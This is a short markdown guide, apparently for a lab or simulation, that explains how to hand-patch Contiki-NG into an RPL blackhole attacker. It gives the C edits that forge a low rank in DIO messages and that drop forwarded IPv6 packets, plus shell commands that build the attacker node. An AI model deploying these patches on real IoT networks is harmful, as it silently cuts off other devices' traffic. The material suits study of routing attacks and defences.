# Manual patch (fallback if `setup-attack.sh` can't find a line)

The blackhole attack is **two small edits** to Contiki-NG, both guarded by
`#ifdef BLACKHOLE_ATTACK` so only the attacker node is affected. Do this only if
the automatic script failed.

---

## Edit 1 — ATTRACT: forge a low rank

File: `/home/user/contiki-ng/os/net/routing/rpl-lite/rpl-icmp6.c`
(inside the function `rpl_icmp6_dio_output`, around line 427).

**Find:**
```c
  set16(buffer, pos,
        rpl_get_leaf_only() ? RPL_INFINITE_RANK : curr_instance.dag.rank);
```
**Replace with:**
```c
#ifdef BLACKHOLE_ATTACK
  set16(buffer, pos, 256); /* Blackhole step 1: forged low rank to attract traffic */
#else
  set16(buffer, pos,
        rpl_get_leaf_only() ? RPL_INFINITE_RANK : curr_instance.dag.rank);
#endif
```

---

## Edit 2 — DROP: discard forwarded packets

File: `/home/user/contiki-ng/os/net/ipv6/uip6.c`
(inside `uip_process`, the router forwarding branch, around line 1484).

**Find:**
```c
      LOG_INFO("Forwarding packet to next hop, dest: ");
```
**Replace with:**
```c
#ifdef BLACKHOLE_ATTACK
      LOG_WARN("BLACKHOLE: dropping forwarded packet\n");
      goto drop; /* Blackhole step 2: swallow traffic we should relay */
#endif
      LOG_INFO("Forwarding packet to next hop, dest: ");
```

---

## Then create the attacker app

```bash
cd /home/user/contiki-ng
cp -r examples/rpl-udp examples/rpl-blackhole
printf '\nCFLAGS += -DBLACKHOLE_ATTACK=1\nCFLAGS += -DLOG_CONF_LEVEL_RPL=LOG_LEVEL_INFO\nCFLAGS += -DLOG_CONF_LEVEL_IPV6=LOG_LEVEL_WARN\n' >> examples/rpl-blackhole/Makefile
printf '\nCFLAGS += -DLOG_CONF_LEVEL_RPL=LOG_LEVEL_INFO\n' >> examples/rpl-udp/Makefile
```

## Why it works

- **Edit 1** writes a fake rank (256 = the minimum, "I am next to the root") into
  the attacker's DIO. Neighbours run their Objective Function, believe it, and pick
  the attacker as preferred parent. That is the *sinkhole* that puts the attacker on
  the path.
- **Edit 2** sits in the IPv6 forwarding path. When the attacker receives a packet
  addressed to someone else (i.e. traffic it is supposed to relay toward the root),
  it jumps straight to `drop` instead of forwarding. That is the *blackhole*.
- The attacker's **own** packets are not "forwarded", so they still reach the root —
  which is why the attacker looks like a normal, working node.
- Only the attacker is compiled with `-DBLACKHOLE_ATTACK=1`, so honest nodes behave
  normally (they compile the `#else` branch and never hit the `goto drop`).
